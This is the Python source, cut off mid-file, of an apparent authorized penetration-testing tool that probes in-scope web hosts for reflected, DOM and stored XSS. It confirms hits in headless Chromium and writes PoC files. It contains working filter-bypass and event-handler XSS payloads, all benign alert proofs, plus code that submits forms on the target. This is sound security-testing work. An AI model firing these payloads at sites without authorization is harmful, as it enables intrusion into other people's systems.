#!/usr/bin/env python3
"""verify/xss.py -- active XSS verification against an UNDERTOW engagement's
own recon output.

    python3 verify/xss.py <engagement_folder> [--timeout 10] [--delay 0.2]
                           [--max-candidates 150] [--no-mutations]

This is a separate, explicitly-invoked tool, not part of the default
Stage 0-11 pipeline (see verify/common.py's module docstring and CLAUDE.md's
"verify/" section for why that split exists). It sends real payloads at
in-scope hosts -- make sure the engagement's authorization actually covers
active exploitation testing, not just recon, before running this against a
real client target.

Method, in two stages per candidate:

  1. Context + encoding probe (one request). A random alphanumeric marker,
     immediately followed by each of a fixed set of special characters
     (each tagged with its own letter), is sent as the parameter value.
     Finding the marker in the response tells us WHERE it landed (html body
     text / an HTML attribute / a JS string / an HTML comment -- detect_context())
     and, for each tagged character, whether it survived raw, was dropped, or
     came back as a recognized encoded form -- analyze_char_probe(). That is
     enough to produce a first verdict (verdict_for()) without ever sending
     anything that looks like an attack string.

  2. Mutation escalation (optional, on by default), only for contexts where
     stage 1 didn't already prove the input is flatly encoded-everywhere-safe:
     a battery of real payload variants (HTML_FILTER_BYPASS_MUTATIONS,
     EVENT_HANDLER_PAYLOADS, plus a small JS-string-specific set) is sent one
     at a time; each is checked for byte-for-byte reflection in the response.
     An exact, unmodified reflection in a context stage 1 already showed can
     execute is strong evidence of a real, working bypass -- this is a
     non-browser tool, so DOM-based / JS-sink-mediated execution still needs
     a human (or a headless-browser follow-up) to actually fire the payload
     and watch it run; results are labelled accordingly, never overclaimed.

Output: Loot/verification/xss/xss_verification.txt (human-readable),
Loot/verification/xss/xss_verification.json (structured, candidate list for a
future grading.py integration), Loot/verification/xss/all_findings.html (one
self-contained overview of every confirmed finding with screenshots, params
and one-click PoC URLs), plus one folder per confirmed finding with its own
poc.html + screenshot.png -- all under Loot/verification/xss/ in the target
engagement folder.

Stored XSS tier (opt-in: --stored; pair with --cookie/--header for
auth-gated forms): crawls discovered pages with the supplied session, finds
POST forms, submits a marker-bearing payload in each field, then re-fetches
pages looking for the payload rendered unescaped in an HTML response --
browser-confirmed when its alert(marker) fires on the rendering page.
Submitting forms WRITES DATA on the target, which is why it is opt-in.

DOM XSS tier (third stage, on by default when a browser is available):
server-side reflection only catches parameters the SERVER echoes back -- a
DOM sink (innerHTML / jQuery.html / document.write / location.hash) consumes
the same parameter purely client-side, with a byte-identical server response
whatever we send. For every GET candidate the reflection probe did not
confirm, the tool also loads the URL (payload as the parameter value) in a
shared headless-Chromium session and watches for the payload's own
alert(marker) to fire; fragment-only sinks (location.hash) are probed the
same way against every discovered HTML page, since a fragment is never sent
to the server and can never appear as a query-parameter candidate.
"""
from __future__ import annotations

import argparse
import base64
import html
import json
import re
import shlex
import string
import sys
import time
from html.parser import HTMLParser
from pathlib import Path
from urllib.parse import quote, urljoin, urlsplit

import requests

sys.path.insert(0, str(Path(__file__).resolve().parent))
import common  # noqa: E402


# --------------------------------------------------------------- probe chars

PROBE_CHARS = ['<', '>', '"', "'", '`', '/', '(', ')']

# Recognized encoded forms per character, so a transformed-but-safe char can
# be told apart from one that was silently dropped/mangled into something we
# don't recognize (the latter is reported conservatively, never assumed safe).
COMMON_ENCODINGS: dict[str, list[str]] = {
    '<': ['&lt;', '&#60;', '&#x3c;', '&#x3C;', '\\u003c', '\\u003C', '%3C', '%3c'],
    '>': ['&gt;', '&#62;', '&#x3e;', '&#x3E;', '\\u003e', '\\u003E', '%3E', '%3e'],
    '"': ['&quot;', '&#34;', '&#x22;', '&#x22', '\\"', '\\u0022', '%22'],
    "'": ['&#39;', '&apos;', '&#x27;', '&#x27', "\\'", '\\u0027', '%27'],
    '`': ['&#96;', '&#x60;', '\\u0060', '%60'],
    '/': ['&#47;', '\\/', '%2F', '%2f'],
    '(': ['&#40;', '\\u0028', '%28'],
    ')': ['&#41;', '\\u0029', '%29'],
}


class CharResult:
    __slots__ = ("char", "raw_present", "stripped", "encoded_as")

    def __init__(self, char: str, raw_present: bool, stripped: bool, encoded_as: str | None):
        self.char = char
        self.raw_present = raw_present
        self.stripped = stripped
        self.encoded_as = encoded_as

    def label(self) -> str:
        if self.raw_present:
            return "raw"
        if self.encoded_as:
            return f"encoded({self.encoded_as})"
        return "stripped/unknown"


def build_probe_value(marker: str) -> str:
    tags = string.ascii_uppercase
    parts = [marker]
    for tag, ch in zip(tags, PROBE_CHARS):
        parts.append(f"{tag}{ch}")
    return "".join(parts)


def analyze_char_probe(response_text: str, marker: str) -> dict[str, CharResult] | None:
    idx = response_text.find(marker)
    if idx == -1:
        return None
    tail = response_text[idx + len(marker): idx + len(marker) + 600]
    results: dict[str, CharResult] = {}
    for tag, ch in zip(string.ascii_uppercase, PROBE_CHARS):
        tag_pos = tail.find(tag)
        if tag_pos == -1:
            results[ch] = CharResult(ch, raw_present=False, stripped=True, encoded_as=None)
            continue
        after = tail[tag_pos + 1: tag_pos + 1 + 12]
        if after.startswith(ch):
            results[ch] = CharResult(ch, raw_present=True, stripped=False, encoded_as=None)
            continue
        found_enc = next((e for e in COMMON_ENCODINGS.get(ch, []) if after.startswith(e)), None)
        if found_enc:
            results[ch] = CharResult(ch, raw_present=False, stripped=False, encoded_as=found_enc)
        else:
            results[ch] = CharResult(ch, raw_present=False, stripped=True, encoded_as=None)
    return results


# --------------------------------------------------------------- context detection

def detect_context(response_text: str, marker: str) -> str:
    """Heuristic, best-effort classification of where the marker landed.
    Deliberately conservative: anything it can't confidently place is
    returned as 'needs_manual_review' rather than guessed."""
    idx = response_text.find(marker)
    if idx == -1:
        return "not_reflected"
    before = response_text[max(0, idx - 300): idx]

    last_script_open = before.rfind("<script")
    last_script_close = before.rfind("</script>")
    if last_script_open > last_script_close:
        tail_before = before[last_script_open:]
        dq = tail_before.count('"') - tail_before.count('\\"')
        sq = tail_before.count("'") - tail_before.count("\\'")
        if dq % 2 == 1:
            return "js_double_quoted_string"
        if sq % 2 == 1:
            return "js_single_quoted_string"
        return "js_raw"

    if before.rfind("<!--") > before.rfind("-->"):
        return "html_comment"

    last_lt = before.rfind("<")
    last_gt = before.rfind(">")
    if last_lt > last_gt:
        tag_tail = before[last_lt:]
        dq_idx = tag_tail.rfind('"')
        sq_idx = tag_tail.rfind("'")
        if dq_idx > sq_idx and tag_tail[: dq_idx + 1].count('"') % 2 == 1:
            return "html_attr_double_quoted"
        if sq_idx > dq_idx and tag_tail[: sq_idx + 1].count("'") % 2 == 1:
            return "html_attr_single_quoted"
        return "html_attr_unquoted_or_tagname"

    return "html_body"


EXEC_CHARS_BY_CONTEXT: dict[str, list[str]] = {
    "html_body": ['<', '>'],
    "html_attr_double_quoted": ['"', '<', '>'],
    "html_attr_single_quoted": ["'", '<', '>'],
    "js_double_quoted_string": ['"'],
    "js_single_quoted_string": ["'"],
}

# Contexts where the fixed 8-char probe can't fully characterise the risk
# (an unquoted attribute breaks on a raw space, which isn't one of our probe
# chars; an HTML comment needs "-->" specifically) -- always hand these to a
# human rather than asserting a verdict our probe can't actually support.
ALWAYS_MANUAL_CONTEXTS = {"html_attr_unquoted_or_tagname", "html_comment", "js_raw"}


def verdict_for(context: str, chars: dict[str, CharResult]) -> str:
    if context == "not_reflected":
        return "not_reflected"
    if context in ALWAYS_MANUAL_CONTEXTS:
        return "needs_manual_review"
    needed = EXEC_CHARS_BY_CONTEXT.get(context, ['<', '>'])
    if all(chars[c].raw_present for c in needed if c in chars):
        return "reflected_unescaped_exec"
    if context in ("js_double_quoted_string", "js_single_quoted_string"):
        # the breakout quote is still encoded, so this exact sink can't be
        # broken out of -- but the value sits unescaped inside a JS string
        # literal the app may hand to another sink (JSON API response fed to
        # a second page, etc.); confirmed real case this session:
        # ginandjuice.shop's /catalog/subscribe reflected unescaped into a
        # JSON string with no working breakout found via curl alone.
        return "reflected_encoded_nonexec_followup"
    return "reflected_encoded"


# --------------------------------------------------------------- mutation batteries

CORE_CALL = "alert(document.domain)"


def _breakout_prefix(context: str) -> str:
    if context == "html_attr_double_quoted":
        return '">'
    if context == "html_attr_single_quoted":
        return "'>"
    return ""  # html_body / js_raw: already free to open a new tag


def html_filter_bypass_mutations(context: str) -> list[tuple[str, str]]:
    """15 variants of a <script>-based alert, each defeating a different
    class of naive filter. The char probe already tells us whether raw
    '<'/'>'/quote characters pass through at all -- these test whether the
    ASSEMBLED, recognizable payload still gets through even when the
    characters that make it up are individually allowed, since a
    keyword/signature-based filter is a layer independent of character-level
    output encoding."""
    pre = _breakout_prefix(context)
    core = CORE_CALL
    b64 = base64.b64encode(core.encode()).decode()
    payloads = [
        ("plain", f"<script>{core}</script>"),
        ("case_variation", "<ScRiPt>alert(document.domain)</sCriPt>"),
        # Defeats a single-pass literal-substring stripper: removing the one
        # inner "<script>" match leaves "<scr" + "ipt>" = "<script>" again.
        ("nested_tag_strip_opening", f"<scr<script>ipt>{core}</script>"),
        ("nested_tag_strip_closing", f"<script>{core}</scr</script>ipt>"),
        # A JS comment is a no-op between a reference and its call -- defeats
        # a filter matching the exact adjacent substring "alert(" or ")</script>".
        ("inline_comment_split", f"<script>/**/alert/**/(document.domain)/**/</script>"),
        # The real "concatenated strings" bypass: the literal substring
        # "alert" never appears -- 'al'+'ert' is only joined into that string
        # by the JS engine at runtime, via bracket-notation property access.
        ("bracket_notation_concat", "<script>window['al'+'ert'](document.domain)</script>"),
        ("bracket_notation_fromcharcode",
         "<script>window[String.fromCharCode(97,108,101,114,116)](document.domain)</script>"),
        # Only meaningful if the backend decodes percent-encoding twice; the
        # literal wire bytes below are %253C (NOT further encoded by us), so
        # a single server-side decode pass yields %3C text, not "<". A
        # genuine double-decode bug is what would turn this into a real "<".
        ("double_url_encoded", "%253Cscript%253Ealert(document.domain)%253C/script%253E"),
        ("html_entity_named", "&lt;script&gt;alert(document.domain)&lt;/script&gt;"),
        ("html_entity_decimal", "&#60;script&#62;alert(document.domain)&#60;/script&#62;"),
        ("html_entity_hex", "&#x3C;script&#x3E;alert(document.domain)&#x3C;/script&#x3E;"),
        # Legacy null-byte truncation bug class: a filter whose own string
        # handling stops at \x00 may see only the text before it, while the
        # actual reflected output (most modern runtimes aren't null-terminated)
        # still carries everything after it.
        ("null_byte_split", f"<script>{core[:5]}\x00{core[5:]}</script>"),
        # Self-contained: the literal word "alert" never appears in the
        # request at all, it's reconstructed from base64 at execution time.
        ("base64_eval_img", f"<img src=x onerror=eval(atob('{b64}'))>"),
        # No "script" substring anywhere -- defeats a filter that only
        # blocks that one keyword and misses other executable tags.
        ("svg_onload_no_script_kw", "<svg onload=alert(document.domain)>"),
        ("object_data_no_script_kw", "<object data=javascript:alert(document.domain)>"),
    ]
    return [(name, pre + payload) for name, payload in payloads]


def event_handler_payloads(context: str) -> list[tuple[str, str]]:
    """15 established event-handler/tag combinations, for when a filter
    blocks '<script'/'alert(' specifically but misses the long tail of other
    DOM event handlers and executable tags."""
    pre = _breakout_prefix(context)
    core = CORE_CALL
    payloads = [
        ("svg_onload", f"<svg onload={core}>"),
        ("img_onerror", f"<img src=x onerror={core}>"),
        ("input_autofocus_onfocus", f"<input autofocus onfocus={core}>"),
        ("select_autofocus_onfocus", f"<select autofocus onfocus={core}>"),
        ("textarea_autofocus_onfocus", f"<textarea autofocus onfocus={core}>"),
        # Deprecated/removed in current browsers -- kept for legacy-stack coverage,
        # same framework-aware philosophy the rest of UNDERTOW follows.
        ("keygen_autofocus_onfocus", f"<keygen autofocus onfocus={core}>"),
        ("details_ontoggle", f"<details open ontoggle={core}>"),
        ("marquee_onstart", f"<marquee onstart={core}>"),
        ("video_source_onerror", f"<video><source onerror={core}></video>"),
        ("audio_onerror", f"<audio src=x onerror={core}>"),
        ("iframe_src_javascript_uri", f"<iframe src=javascript:{core}>"),
        # Context-dependent reliability: only fires if this lands somewhere
        # the engine still treats as defining <body>'s own onload.
        ("body_onload", f"<body onload={core}>"),
        ("div_onpointerenter",
         f"<div onpointerenter={core} style=position:fixed;top:0;left:0;width:100%;height:100%;z-index:9999>"),
        ("a_href_javascript_uri", f"<a href=javascript:{core}>click"),
        ("object_data_javascript_uri", f"<object data=javascript:{core}>"),
    ]
    return [(name, pre + payload) for name, payload in payloads]


def js_string_bypass_mutations(context: str) -> list[tuple[str, str]]:
    """A smaller, separate set for js_double_quoted_string /
    js_single_quoted_string contexts specifically -- these target the JS
    engine's own string-literal decoding, not HTML parsing, so a
    <script>-tag payload makes no sense here."""
    core = CORE_CALL
    return [
        ("plain", direct_exec_payload(context)),
        # The JS engine itself decodes \uXXXX as part of normal string-literal
        # parsing -- this bypasses a filter that only pattern-matches a raw
        # quote character, since no literal quote appears in the request.
        ("unicode_escape_quote_dq", f"\\u0022;{core};//"),
        ("unicode_escape_quote_sq", f"\\u0027;{core};//"),
        # Classic trailing-backslash bypass: if the filter naively inserts
        # its own escaping backslash before any quote it finds, supplying our
        # own trailing backslash first can cause the two to pair up,
        # un-escaping the quote that follows.
        ("trailing_backslash_dq", f"\\\";{core};//"),
        ("trailing_backslash_sq", f"\\';{core};//"),
        # Unicode line/paragraph separators: some engines/transpilers treat
        # these as a statement terminator without needing a quote at all.
        ("unicode_line_separator", f"\u2028{core}\u2028"),
    ]


# --------------------------------------------------------------- per-candidate run

def is_html_content_type(content_type: str) -> bool:
    """Whether a browser will actually parse this response as an HTML
    document (and could execute markup in it). A JSON/text/XML response that
    echoes our payload does NOT execute on direct navigation -- Chrome
    renders application/json as text -- so a raw reflection there is not
    confirmed XSS (it is JSON/text injection that only becomes XSS if some
    client-side consumer injects it into the DOM). Missing Content-Type is
    treated as HTML: with no declared type the browser sniffs and may render
    the body as HTML."""
    ct = (content_type or "").strip().lower()
    return not ct or "html" in ct


def probe_candidate(session, cand: "common.Candidate", hosts: set[str], timeout: float):
    marker = common.random_marker()
    probe_value = build_probe_value(marker)
    try:
        if cand.method == "POST":
            resp = session.post(
                cand.url.split("?", 1)[0], data={cand.param: probe_value},
                timeout=timeout, allow_redirects=True,
            )
        else:
            test_url = common.set_param(cand.url, cand.param, probe_value)
            if not common.is_inscope_url(test_url, hosts):
                return None
            resp = common.get_inscope(session, test_url, hosts, timeout=timeout)
    # ValueError: requests parses a redirect Location header even when not
    # following it, and a payload-mangled Location raises ValueError (not a
    # RequestException) -- see common.get_inscope's docstring.
    except (requests.exceptions.RequestException, ValueError) as exc:
        return {"error": str(exc)}

    text = resp.text
    content_type = resp.headers.get("Content-Type", "")
    context = detect_context(text, marker)
    chars = analyze_char_probe(text, marker)
    if chars is None:
        return {
            "marker": marker, "status": resp.status_code, "context": "not_reflected",
            "chars": {}, "verdict": "not_reflected", "mutations": [],
            "content_type": content_type,
        }
    if not is_html_content_type(content_type):
        # Reflected raw, but into a non-HTML response (application/json,
        # text/plain, ...): browsers don't execute it on direct navigation.
        # Never confirm from reflection alone here -- surface it for manual
        # review (a JSON/JS consumer on some page could still turn it into
        # DOM XSS; that needs a human to trace).
        body_kind = "json" if "json" in content_type.lower() else "non_html"
        return {
            "marker": marker, "status": resp.status_code,
            "context": f"{body_kind}_body",
            "chars": {c: r.label() for c, r in chars.items()},
            "verdict": "needs_manual_review", "mutations": [],
            "content_type": content_type,
            "note": (f"reflected unescaped in a non-HTML response "
                     f"(Content-Type: {content_type or 'unknown'}) -- not executed "
                     f"by a browser on direct navigation; confirm only if a client-side "
                     f"consumer injects this value into the DOM"),
        }
    verdict = verdict_for(context, chars)
    return {
        "marker": marker, "status": resp.status_code, "context": context,
        "chars": {c: r.label() for c, r in chars.items()}, "verdict": verdict,
        "mutations": [], "content_type": content_type,
    }


def run_mutations(session, cand: "common.Candidate", hosts: set[str], context: str, timeout: float, delay: float):
    results = []
    if context in ("js_double_quoted_string", "js_single_quoted_string"):
        battery = js_string_bypass_mutations(context)
    else:
        battery = html_filter_bypass_mutations(context) + event_handler_payloads(context)

    for name, payload in battery:
        time.sleep(delay)
        # Wrap in unique markers rather than checking `payload in resp.text`
        # directly: a server that escapes a character ADJACENT to ours (e.g.
        # doubling a backslash right before a quote we supplied) can leave
        # our shorter payload trivially contained inside the longer escaped
        # string, substring-matching as a false "intact". Markers pin down
        # both ends so any inserted/removed character anywhere in or next to
        # the payload breaks the exact match instead.
        lmark, rmark = common.random_marker("utwL"), common.random_marker("utwR")
        wrapped = f"{lmark}{payload}{rmark}"
        try:
            if cand.method == "POST":
                resp = session.post(
                    cand.url.split("?", 1)[0], data={cand.param: wrapped},
                    timeout=timeout, allow_redirects=True,
                )
            else:
                test_url = common.set_param(cand.url, cand.param, wrapped)
                if not common.is_inscope_url(test_url, hosts):
                    continue
                resp = common.get_inscope(session, test_url, hosts, timeout=timeout)
            intact = f"{lmark}{payload}{rmark}" in resp.text
        # ValueError alongside RequestException: a payload-mangled redirect
        # Location raises ValueError out of requests (see common.get_inscope).
        except (requests.exceptions.RequestException, ValueError) as exc:
            results.append({"name": name, "payload": payload, "error": str(exc)})
            continue
        results.append({"name": name, "payload": payload, "reflected_intact": intact})
    return results


ESCALATE_VERDICTS = {
    "reflected_unescaped_exec", "reflected_encoded_nonexec_followup", "reflected_encoded",
}

# Mutations that only prove anything given an extra, unverified downstream
# step (a double percent-decode, a second HTML-entity decode) -- an "intact"
# result on one of these is real diagnostic signal, but promoting it straight
# to "here is your confirmed PoC payload" would overclaim.
NEEDS_SECONDARY_DECODE = {
    "double_url_encoded", "html_entity_named", "html_entity_decimal", "html_entity_hex",
}
# null_byte_split's payload contains a literal \x00: real, but no POSIX argv
# can carry one, so it can never be the copy-pasteable PoC even when intact.
NOT_POC_SAFE = NEEDS_SECONDARY_DECODE | {"null_byte_split"}


def direct_exec_payload(context: str) -> str:
    """The real, minimal payload a context that passes verdict_for()'s
    required raw characters would need -- this is only a hypothesis until a
    mutation run actually sends it and confirms it lands intact (its own
    'plain' battery entry does exactly that). The per-character probe alone
    never proves an assembled, recognizable payload survives a keyword/
    signature filter layered on top of character-level encoding -- see
    CLAUDE.md's verify/ notes for the real false-positive this caused before
    the fix (a WAF that strips the literal word "script" still passed every
    individual character probe raw)."""
    if context == "js_double_quoted_string":
        return f'";{CORE_CALL};//'
    if context == "js_single_quoted_string":
        return f"';{CORE_CALL};//"
    return _breakout_prefix(context) + f"<script>{CORE_CALL}</script>"


def classify_confirmed(mutations: list[dict]):
    """(confirmed, payload, evidence_name) -- confirmed only on verified
    mutation evidence (every battery includes a 'plain' entry equal to
    direct_exec_payload(), so this still prefers the simplest PoC when it
    actually survived); the char-probe verdict alone is never enough, since
    it can't see a keyword/signature filter layered over character-level
    encoding. Never promotes a NOT_POC_SAFE mutation even if it reflected
    intact."""
    plain = next((m for m in mutations if m["name"] == "plain" and m.get("reflected_intact")), None)
    if plain:
        return True, plain["payload"], "plain"
    for m in mutations:
        if m.get("reflected_intact") and m["name"] not in NOT_POC_SAFE:
            return True, m["payload"], m["name"]
    return False, None, None


def build_poc_curl(cand: "common.Candidate", payload: str) -> str:
    if cand.method == "POST":
        base = cand.url.split("?", 1)[0]
        return (f"curl -sk -X POST --data-urlencode "
                f"{shlex.quote(f'{cand.param}={payload}')} {shlex.quote(base)}")
    url = common.set_param(cand.url, cand.param, payload)
    return f"curl -sk {shlex.quote(url)}"


def browser_verify(url: str, out_path: Path, timeout_s: float) -> dict:
    """Navigate a real headless Chromium to the PoC URL and watch for the
    payload's own alert() to actually fire -- this is the one part of the
    tool that proves real execution rather than just 'the server didn't
    transform our text'. Screenshot is saved regardless, as evidence either
    way. GET-only: a POST PoC can't be replayed by a plain page.get()."""
    try:
        from selenium import webdriver
        from selenium.webdriver.chrome.options import Options
        from selenium.webdriver.chrome.service import Service
    except ImportError:
        return {"available": False, "error": "selenium not installed"}

    chromium = common.find_binary(common.CHROMIUM_BINARIES)
    chromedriver = common.find_binary(common.CHROMEDRIVER_BINARIES)
    if not chromium or not chromedriver:
        return {"available": False, "error": "chromium/chromedriver binary not found"}

    from selenium.common.exceptions import NoAlertPresentException, UnexpectedAlertPresentException

    opts = Options()
    opts.binary_location = chromium
    opts.add_argument("--headless=new")
    opts.add_argument("--no-sandbox")
    opts.add_argument("--ignore-certificate-errors")
    opts.add_argument("--window-size=1280,900")
    service = Service(executable_path=chromedriver)
    driver = None
    try:
        driver = webdriver.Chrome(options=opts, service=service)
        driver.set_page_load_timeout(timeout_s)
        try:
            driver.get(url)
        except Exception:
            pass  # a dialog firing mid-load can itself raise here -- still checked below

        # get() can return before the page's own <script> has actually run,
        # so a dialog check immediately after it is a real race, not a
        # reliable negative -- poll briefly before giving up.
        fired_message = None
        for _ in range(10):
            try:
                alert = driver.switch_to.alert
                fired_message = alert.text
                alert.accept()
                break
            except NoAlertPresentException:
                time.sleep(0.3)
            except Exception:
                break

        shot_ok = True
        try:
            driver.save_screenshot(str(out_path))
        except UnexpectedAlertPresentException:
            # the dialog appeared between our poll above and this call --
            # that's itself proof it fired; accept it and retry the shot.
            if fired_message is None:
                try:
                    alert = driver.switch_to.alert
                    fired_message = alert.text
                    alert.accept()
                except Exception:
                    pass
            try:
                driver.save_screenshot(str(out_path))
            except Exception:
                shot_ok = False
        except Exception:
            shot_ok = False
        return {
            "available": True, "fired": fired_message is not None,
            "message": fired_message, "screenshot_saved": shot_ok, "error": None,
        }
    except Exception as exc:
        return {"available": True, "fired": False, "message": None,
                "screenshot_saved": False, "error": str(exc)}
    finally:
        if driver is not None:
            try:
                driver.quit()
            except Exception:
                pass


# --------------------------------------------------------------- DOM XSS tier

# DOM sinks (innerHTML / jQuery.html / document.write) execute only once page
# JavaScript consumes attacker input -- the server response is identical
# whatever we send, so the reflection probe can never see these. Each payload
# carries a random marker inside alert() so a fired dialog can only be OUR
# payload's, never some unrelated page script's.
DOM_PAYLOAD_TEMPLATES = (
    "<img src=x onerror=alert('{marker}')>",
    "<svg onload=alert('{marker}')>",
    "<script>alert('{marker}')</script>",
)

# Pages whose URL path is clearly not an HTML document are never worth a
# fragment-XSS browser pass.
_DOM_HASH_SKIP_EXT = re.compile(
    r"\.(js|mjs|css|map|png|jpe?g|gif|svg|ico|webp|avif|bmp|woff2?|ttf|eot|otf|"
    r"mp[34]|webm|avi|mov|pdf|docx?|xlsx?|pptx?|zip|gz|tgz|rar|7z|txt|xml|json)$",
    re.IGNORECASE)
_DOM_HASH_SKIP_PATH = re.compile(
    r"log-?out|sign-?out|delete|remove|destroy|unsubscribe|deactivate", re.IGNORECASE)


def _parse_cookie_header(cookie: str | None) -> list[tuple[str, str]]:
    pairs: list[tuple[str, str]] = []
    for part in (cookie or "").split(";"):
        name, sep, value = part.strip().partition("=")
        if sep and name.strip():
            pairs.append((name.strip(), value.strip()))
    return pairs


class DomBrowser:
    """One shared headless-Chromium session for DOM-XSS checks: spawning a
    fresh browser per probe would make checking every candidate too slow, so
    a single driver is navigated page-by-page across the whole pass."""

    def __init__(self, timeout_s: float, cookie: str | None = None,
                 headers: dict[str, str] | None = None):
        self.timeout_s = timeout_s
        self.driver = None
        self.error = None
        self.cookie_pairs = _parse_cookie_header(cookie)
        self.headers = dict(headers or {})
        self._cookie_origin = None
        try:
            from selenium import webdriver
            from selenium.webdriver.chrome.options import Options
            from selenium.webdriver.chrome.service import Service
        except ImportError:
            self.error = "selenium not installed"
            return
        chromium = common.find_binary(common.CHROMIUM_BINARIES)
        chromedriver = common.find_binary(common.CHROMEDRIVER_BINARIES)
        if not chromium or not chromedriver:
            self.error = "chromium/chromedriver binary not found"
            return
        opts = Options()
        opts.binary_location = chromium
        opts.add_argument("--headless=new")
        opts.add_argument("--no-sandbox")
        opts.add_argument("--ignore-certificate-errors")
        opts.add_argument("--window-size=1280,900")
        # Eager: return as soon as the DOM is interactive -- enough for the
        # page's own scripts to have run, and much faster than waiting for
        # every subresource on slow wild hosts.
        opts.page_load_strategy = "eager"
        service = Service(executable_path=chromedriver)
        try:
            self.driver = webdriver.Chrome(options=opts, service=service)
            self.driver.set_page_load_timeout(timeout_s)
            if self.headers:
                # Authorization/custom headers can't be set by add_cookie --
                # CDP applies them to every request in this browser session.
                self.driver.execute_cdp_cmd("Network.enable", {})
                self.driver.execute_cdp_cmd("Network.setExtraHTTPHeaders",
                                            {"headers": self.headers})
        except Exception as exc:
            self.driver = None
            self.error = str(exc)

    def _ensure_cookie(self, url: str) -> None:
        """Apply configured cookies for url's origin (once per origin):
        navigate to the origin first so the cookie jar has a domain to attach
        them to, then add each pair."""
        if not self.cookie_pairs or self.driver is None:
            return
        parts = urlsplit(url)
        origin = f"{parts.scheme}://{parts.netloc}"
        if origin == self._cookie_origin:
            return
        try:
            self.driver.get(origin + "/")
        except Exception:
            pass
        for name, value in self.cookie_pairs:
            try:
                self.driver.add_cookie({"name": name, "value": value, "path": "/"})
            except Exception:
                pass
        self._cookie_origin = origin

    @property
    def available(self) -> bool:
        return self.driver is not None

    def try_payload(self, url: str, marker: str) -> dict:
        """Navigate to url and wait for the payload's own alert(marker) to
        fire. Returns {'fired', 'message', 'error'}."""
        from selenium.common.exceptions import NoAlertPresentException
        fired_message = None
        error = None
        self._ensure_cookie(url)
        try:
            self.driver.get(url)
        except Exception:
            pass  # a dialog firing mid-load can raise here -- still checked below
        for _ in range(8):
            try:
                alert = self.driver.switch_to.alert
                fired_message = alert.text
                alert.accept()
                break
            except NoAlertPresentException:
                time.sleep(0.25)
            except Exception as exc:
                error = str(exc)
                break
        if fired_message is not None and fired_message.strip() != marker:
            fired_message = None  # someone else's dialog -- not our payload
        return {
            "fired": fired_message is not None,
            "message": fired_message,
            "error": error,
        }

    def capture(self, out_path: Path) -> bool:
        try:
            self.driver.save_screenshot(str(out_path))
            return True
        except Exception:
            return False

    def close(self) -> None:
        if self.driver is not None:
            try:
                self.driver.quit()
            except Exception:
                pass
            self.driver = None


def dom_test_param(dom: DomBrowser, cand: "common.Candidate", hosts: set[str]) -> dict:
    """Try each DOM payload as the candidate parameter's value. Returns the
    first marker-confirmed firing result, or {'fired': False}."""
    for template in DOM_PAYLOAD_TEMPLATES:
        marker = common.random_marker("utwdom")
        payload = template.format(marker=marker)
        test_url = common.set_param(cand.url, cand.param, payload)
        if not common.is_inscope_url(test_url, hosts):
            continue
        res = dom.try_payload(test_url, marker)
        if res["fired"]:
            return {"fired": True, "message": res["message"], "payload": payload,
                    "url": test_url, "marker": marker}
    return {"fired": False}


def dom_test_hash(dom: DomBrowser, page_url: str, hosts: set[str]) -> dict:
    """Try each DOM payload in the URL fragment of a discovered page
    (location.hash -> innerHTML / jQuery.html sinks). A fragment is never
    sent to the server, so no query-parameter candidate can represent it."""
    for template in DOM_PAYLOAD_TEMPLATES:
        marker = common.random_marker("utwdom")
        payload = template.format(marker=marker)
        test_url = page_url.split("#", 1)[0] + "#" + quote(payload, safe="")
        if not common.is_inscope_url(test_url, hosts):
            continue
        res = dom.try_payload(test_url, marker)
        if res["fired"]:
            return {"fired": True, "message": res["message"], "payload": payload,
                    "url": test_url, "marker": marker}
    return {"fired": False}


def _hash_pages(root: Path, hosts: set[str], cap: int) -> list[str]:
    """Discovered HTML-looking pages to run the fragment pass against."""
    urls_file = root / "Loot" / "urls.txt"
    if not urls_file.is_file():
        return []
    pages: list[str] = []
    seen: set[str] = set()
    for line in urls_file.read_text(errors="replace").splitlines():
        url = line.strip().split("#", 1)[0]
        if not url or url in seen:
            continue
        if not common.is_inscope_url(url, hosts):
            continue
        path = urlsplit(url).path or "/"
        if _DOM_HASH_SKIP_EXT.search(path) or _DOM_HASH_SKIP_PATH.search(path):
            continue
        seen.add(url)
        pages.append(url)
        if len(pages) >= cap:
            break
    return pages


def run_dom_hash_pass(dom: DomBrowser, root: Path, hosts: set[str], args,
                      finding_index: int) -> tuple[list[dict], int]:
    """Fragment-only DOM XSS pass over discovered pages. Returns (rows,
    next finding index)."""
    rows: list[dict] = []
    pages = _hash_pages(root, hosts, args.max_hash_pages)
    if pages:
        print(f"[*] DOM fragment pass over {len(pages)} discovered page(s)")
    for page in pages:
        time.sleep(args.delay)
        try:
            res = dom_test_hash(dom, page, hosts)
        except Exception as exc:  # noqa: BLE001
            print(f"    [hash] {page} -> error: {type(exc).__name__}: {exc}")
            continue
        if not res.get("fired"):
            continue
        print(f"    [hash] {page} -> DOM XSS CONFIRMED (alert({res['message']!r}) fired)")
        finding_index += 1
        host = urlsplit(page).hostname or page
        finding_dir = common.finding_folder(root, "xss", finding_index, host, "hash")
        cand_stub = common.Candidate(url=page, param="#hash", method="GET", source="dom-hash")
        row = {
            "url": page, "param": "#hash", "method": "GET", "source": "dom-hash",
            "marker": res["marker"], "status": None, "context": "dom_hash",
            "chars": {}, "verdict": "dom_xss", "mutations": [],
            "confirmed": True, "evidence_name": "dom_hash",
            "evidence_payload": res["payload"],
            "poc_curl": f"curl -sk {shlex.quote(res['url'])}",
            "poc_url": res["url"],
            "browser_confirmed": True, "browser_message": res["message"],
            "screenshot": None, "poc_html": None,
        }
        png_path = finding_dir / "screenshot.png"
        if dom.capture(png_path):
            row["screenshot"] = str(png_path.relative_to(root)).replace("\\", "/")
        poc_path = finding_dir / "poc.html"
        poc_path.write_text(build_poc_html(cand_stub, row, res["url"]), encoding="utf-8")
        row["poc_html"] = str(poc_path.relative_to(root)).replace("\\", "/")
        print(f"       PoC: {row['poc_curl']}")
        print(f"       PoC page: {row['poc_html']}")
        rows.append(row)
    return rows, finding_index


# --------------------------------------------------------------- stored XSS pass

class _Forms(HTMLParser):
    """Minimal HTML form + link parser for the stored-XSS pass."""

    def __init__(self) -> None:
        super().__init__()
        self.forms: list[dict] = []
        self.links: list[str] = []
        self._cur: dict | None = None

    def handle_starttag(self, tag, attrs):
        a = {k: (v or "") for k, v in attrs}
        if tag == "form":
            self._close()
            self._cur = {"action": a.get("action", ""),
                         "method": (a.get("method") or "get").upper(),
                         "fields": []}
        elif tag in ("input", "textarea", "select", "button") and a.get("name"):
            if self._cur is not None:
                self._cur["fields"].append(
